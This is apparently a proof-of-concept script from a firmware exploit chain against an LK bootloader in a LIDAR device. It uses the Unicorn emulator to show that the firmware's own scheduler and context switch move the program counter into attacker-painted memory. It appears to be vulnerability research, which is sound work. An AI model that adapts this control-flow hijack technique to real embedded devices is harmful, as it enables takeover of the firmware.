#!/usr/bin/env python3
"""FULL-SCHEDULER TRANSFER DEMO (Addendum 6b) — LK8167 LIDAR build.

Runs the firmware's OWN scheduler (0x41E19FD0: clz priority-bitmap scan,
run-queue dequeue, thread-state stores) followed by its OWN context switch
(0x41E19B14 -> 0x41E220F0 -> arm_context_switch 0x41E18EFC), with the
chosen thread's saved register frame located in the painted band. The run
ends with PC at the stage-2 marker address (arrival observation; the
instruction-effect verification lives in the composed demo,
composed_chain_demo.py).

Executed instructions (all binary-native, no stubs in the dispatch path):
  0x41E19FD0 scheduler  (clz r4,r2 @0x41E19FE0; queue unlink; bitmap clear)
  0x41E19B14 tail       (r0=old ctx slot; r1=[new+0x2c-ish] saved frame)
  0x41E220F0 thumb bx pc -> ARM 0x41E18EFC
  0x41E18EFC arm_context_switch (stm/str/ldm^/bx lr) -> PC = painted value

Harness-supplied data (mirrors what LK itself would populate):
  - runqueue bitmap @0x41E3B1A0 = 1<<6; queue head @0x41E3B1A4+6*8
  - current-thread pointer @0x41E33B34; current sp-slot @0x41E33A58
  - old/new thread structs @0x44006000/0x44008000 (embedded list nodes,
    state/priority fields, arch-sp slot, saved frame pointer)
  - the new thread's SAVED REGISTER FRAME @0x44010000 — all 12 words
    (r4-r11, ip, sp, lr) painted with 0x44FFF061

Wiring note (honesty): the scheduler tail's r1 bookkeeping (post-writeback
node pointer) means the demo places the saved-frame pointer at both
[new+0x2c] and [new+0x20]; the executed code is unaffected — only which
field feeds r1. In a live scheduler the dequeued thread pointer is carried
in registers the same way.

NOT claimed: on-device tick timing (the scheduling coincidence). Claimed:
the full binary-native dispatch path transfers PC into attacker-painted
memory when the saved frame lies in the paint band.

Run: python3 scheduler_transfer_demo.py
"""
import struct
from unicorn import Uc, UC_ARCH_ARM, UC_MODE_ARM, UcError
from unicorn.arm_const import (UC_ARM_REG_PC, UC_ARM_REG_SP, UC_ARM_REG_R0)
from unicorn.unicorn_const import UC_HOOK_CODE

BASE = 0x41E00000; CODE_LEN = 0x34000
SCHED = 0x41E19FD0; BITMAP = 0x41E3B1A0; QBASE = 0x41E3B1A4
CURTHREAD = 0x41E33B34; SPSLOT = 0x41E33A58
OLD = 0x44006000; NEW = 0x44008000; FRAME = 0x44010000
PAINT = 0x44FFF061; PRIO = 6

def main():
    pl = open('images/lidar/lk_a.bin','rb').read()[0x200:0x200+0x33d38]
    uc = Uc(UC_ARCH_ARM, UC_MODE_ARM)
    uc.mem_map(BASE, CODE_LEN); uc.mem_write(BASE, pl)
    uc.mem_map(0x41E34000, 0x41E3C000 - 0x41E34000)      # .bss globals
    uc.mem_map(0x44000000, 0x45000000 - 0x44000000)      # DRAM band

    head = QBASE + PRIO*8
    uc.mem_write(head, struct.pack('<II', NEW, NEW))     # queue head
    uc.mem_write(NEW, struct.pack('<II', head, head))    # node prev/next
    uc.mem_write(NEW+0x18, struct.pack('<I', 1))         # state
    uc.mem_write(NEW+0x20, struct.pack('<I', FRAME))     # feeds tail r1
    uc.mem_write(NEW+0x1c, struct.pack('<I', NEW+0x2c))  # arch-sp slot ptr
    uc.mem_write(NEW+0x2c, struct.pack('<I', FRAME))     # saved frame ptr
    uc.mem_write(CURTHREAD, struct.pack('<I', OLD))      # current = OLD
    uc.mem_write(OLD, struct.pack('<I', OLD+0x2c))       # old ctx slot
    uc.mem_write(SPSLOT, struct.pack('<I', OLD+0x2c))
    uc.mem_write(OLD+0x2c, struct.pack('<I', 0x44000200))
    for k in range(12):
        uc.mem_write(0x44000200-0x2c+4*k, struct.pack('<I', 0x22222200+k))
    uc.mem_write(BITMAP, struct.pack('<I', 1 << PRIO))
    for k in range(12):                                  # PAINTED saved frame
        uc.mem_write(FRAME+4*k, struct.pack('<I', PAINT))
    uc.mem_write(PAINT & ~1, b'\x42\x20')              # thumb movs r0,#0x42

    state = {}
    def hook(uc, addr, size, ud):
        if addr == (PAINT & ~1):
            state['hit'] = True
            state['r0'] = uc.reg_read(UC_ARM_REG_R0)
            state['pc'] = hex(uc.reg_read(UC_ARM_REG_PC))
            uc.emu_stop()
    uc.hook_add(UC_HOOK_CODE, hook, begin=BASE, end=BASE+CODE_LEN)
    uc.hook_add(UC_HOOK_CODE, hook, begin=PAINT & ~1, end=(PAINT & ~1)+4)
    uc.reg_write(UC_ARM_REG_SP, 0x44019000)
    err = None
    try:
        uc.emu_start(SCHED | 1, 0, count=200000)
    except UcError as e:
        err = str(e)
    bm = struct.unpack('<I', bytes(uc.mem_read(BITMAP, 4)))[0]
    out = {'stage2_marker_executed': state.get('hit', False),
           'pc_at_marker': state.get('pc'),
           'r0_marker_value': hex(state['r0']) if 'r0' in state else None,
           'bitmap_bit_cleared_by_scheduler': (bm & (1 << PRIO)) == 0,
           'error': err}
    import json
    print(json.dumps(out, indent=2))
    print('FULL-SCHEDULER TRANSFER DEMONSTRATED' if out['stage2_marker_executed']
          and out['bitmap_bit_cleared_by_scheduler'] else 'TRANSFER FAILED')

if __name__ == '__main__':
    main()
